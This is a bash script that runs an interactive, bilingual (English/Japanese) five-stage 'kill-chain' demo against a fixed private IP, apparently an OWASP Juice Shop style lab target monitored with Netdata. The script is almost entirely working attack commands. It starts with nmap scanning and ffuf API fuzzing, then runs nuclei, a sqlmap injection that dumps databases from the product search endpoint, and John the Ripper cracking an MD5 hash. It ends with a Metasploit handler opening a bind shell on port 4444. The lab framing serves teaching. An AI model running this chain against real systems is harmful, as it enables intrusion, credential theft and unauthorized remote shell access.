#!/usr/bin/env bash
TARGET="192.168.1.168"
WEB_PORT="3000"

overall_bar() {
    local step=$1
    local total=5
    local label=$2
    local pct=$((step * 100 / total))
    local filled=$((step * 4))
    local empty=$((20 - filled))
    local bar=""
    for ((i=0; i<filled; i++)); do bar+="█"; done
    for ((i=0; i<empty; i++)); do bar+="░"; done

    # Update bottom-right tmux status bar live
    tmux set-option -t woven-ops status-right "#[fg=#39ff14,bold]OVERALL:[${bar}] ${pct}% (${step}/${total}) #[fg=#ff9e00]| %H:%M:%S " 2>/dev/null

    echo -e "\e[1;42;30m 🌐 OVERALL KILL-CHAIN / 全体進行状況 : [${bar}] ${pct}% — STAGE ${step}/${total}: ${label} \e[0m"
}

stage_bar() {
    local pct=$1
    local status_msg=$2
    local filled=$((pct / 5))
    local empty=$((20 - filled))
    local bar=""
    for ((i=0; i<filled; i++)); do bar+="▓"; done
    for ((i=0; i<empty; i++)); do bar+="░"; done
    echo -e "\e[1;36m ⚡ CURRENT STAGE / ステージ進捗     : \e[1;33m[${bar}] ${pct}% — ${status_msg}\e[0m"
}

run_with_stage_bar() {
    local tool_name=$1
    shift
    echo ""
    stage_bar 15 "INITIALIZING ${tool_name} / 初期化中..."
    sleep 0.4
    stage_bar 45 "DEPLOYING PAYLOAD & PROBING TARGET / ターゲット実行中..."
    "$@"
    local rc=$?
    stage_bar 100 "${tool_name} COMPLETE / ステージ完了!"
    echo -e "\e[1;32m================================================================================\e[0m"
    return $rc
}

banner() {
    clear
    echo -e "\e[1;32m================================================================================\e[0m"
    overall_bar "$1" "$2"
    stage_bar 0 "AWAITING OPERATOR DECISION / 判断待機中"
    echo -e "\e[1;32m--------------------------------------------------------------------------------\e[0m"
    figlet -f slant "$3" 2>/dev/null || echo "=== [ $3 ] ==="
    echo -e "\e[1;33m  $4\e[0m"
    echo -e "\e[1;32m================================================================================\e[0m"
}

checkpoint() {
    echo ""
    echo -e "\e[1;33m🧠 [DECISION CHECKPOINT / 判断ポイント]\e[0m"
    echo -e "   \e[1;37mCLUE (手がかり):\e[0m $1"
    echo -e "   \e[1;32mWHY THIS TOOL (選定理由):\e[0m $2"
    echo -e "   \e[1;36mNETDATA WATCH (監視指標):\e[0m $3"
    echo ""
    read -p "👉 Press [ENTER] to deploy $4 (Enterキーで実行)..."
}

# --- STAGE 1: NMAP (20%) ---
banner 1 "RECONNAISSANCE (偵察)" "NMAP RECON" "Network Discovery & Port Fingerprinting | ネットワーク偵察"
checkpoint \
    "We only have target IP $TARGET and need to discover open ports and services." \
    "Nmap identifies live ports first so we pick the right web, API, or IoT tool." \
    "Watch Netdata -> IPv4 TCP Sockets for a sudden SYN/TIME_WAIT spike." \
    "Nmap"
run_with_stage_bar "NMAP" nmap -sV -Pn -p 22,80,3000,8080,8883,30888 "$TARGET"
read -p "👉 Press [ENTER] for Stage 2 (ffuf)..."

# --- STAGE 2: FFUF (40%) ---
banner 2 "API DISCOVERY (探索)" "FFUF FUZZER" "Hidden API Endpoint Discovery | 隠しAPIエンドポイント探索"
checkpoint \
    "Nmap confirmed HTTP service on port $WEB_PORT, but hidden routes aren't linked." \
    "ffuf brute-forces API paths rapidly to uncover login, search, and admin endpoints." \
    "Watch Netdata -> Network Bandwidth (eno1) for inbound HTTP GET bursts." \
    "ffuf"
cat << 'WL' > api_words.txt
api
rest
rest/user/login
rest/products/search
api/Users
metrics
ftp
admin
WL
run_with_stage_bar "FFUF" ffuf -u "http://${TARGET}:${WEB_PORT}/FUZZ" -w api_words.txt -mc 200,301,302,401,403
read -p "👉 Press [ENTER] for Stage 3 (Nuclei)..."

# --- STAGE 3: NUCLEI (60%) ---
banner 3 "VULN SCANNING (脆弱性検査)" "NUCLEI SCAN" "Template-Based Vulnerability Scan | 脆弱性テンプレート検査"
checkpoint \
    "We found active web/API routes on port $WEB_PORT and want fast CVE/misconfig checks." \
    "Nuclei runs YAML templates to catch exposed metrics, headers, and API flaws." \
    "Watch Netdata -> Container CPU & HTTP request rate climb." \
    "Nuclei"
run_with_stage_bar "NUCLEI" nuclei -u "http://${TARGET}:${WEB_PORT}" -severity low,medium,high,critical -silent
read -p "👉 Press [ENTER] for Stage 4 (SQLMap + John)..."

# --- STAGE 4: SQLMAP + JOHN (80%) ---
banner 4 "EXPLOIT & CRACK (侵入・解析)" "SQLMAP & CRACK" "Automated SQLi & Offline Hash Cracking | SQLインジェクション・解析"
checkpoint \
    "Endpoint /rest/products/search?q= reflects input directly into a backend database query." \
    "SQLMap automates SQLi extraction, and John cracks dumped password hashes offline." \
    "Watch Netdata -> CPU 'user' utilization spike as the backend runs injected queries." \
    "SQLMap & John"
run_with_stage_bar "SQLMAP" sqlmap -u "http://${TARGET}:${WEB_PORT}/rest/products/search?q=apple" --batch --banner --dbs

echo ""
echo -e "\e[1;33m🔑 [OFFLINE HASH CRACK DEMO / パスワードハッシュ解析デモ]\e[0m"
echo "admin:5f4dcc3b5aa765d61d8327deb882cf99" > demo_hashes.txt
run_with_stage_bar "JOHN THE RIPPER" bash -c "john --format=Raw-MD5 demo_hashes.txt && john --show --format=Raw-MD5 demo_hashes.txt"
read -p "👉 Press [ENTER] for Stage 5 (Metasploit Handler)..."

# --- STAGE 5: METASPLOIT FRAMEWORK (100%) ---
banner 5 "SHELL ACCESS (権限掌握)" "METASPLOIT" "Bind Shell Connection (Port 4444) | ターゲットシェル接続"
checkpoint \
    "Target port 4444 is open and ready for an interactive post-exploitation session." \
    "Metasploit's multi/handler connects inbound via generic/shell_bind_tcp." \
    "Watch Bottom Pane & Netdata -> Active TCP connection on port 4444!" \
    "Metasploit (msfconsole)"
stage_bar 50 "LAUNCHING MSFCONSOLE & CONNECTING TO ${TARGET}:4444..."
msfconsole -q -x "use exploit/multi/handler; set PAYLOAD generic/shell_bind_tcp; set RHOST 192.168.1.168; set LPORT 4444; exploit"
stage_bar 100 "FULL KILL-CHAIN COMPLETE / 全ステージ完了!"
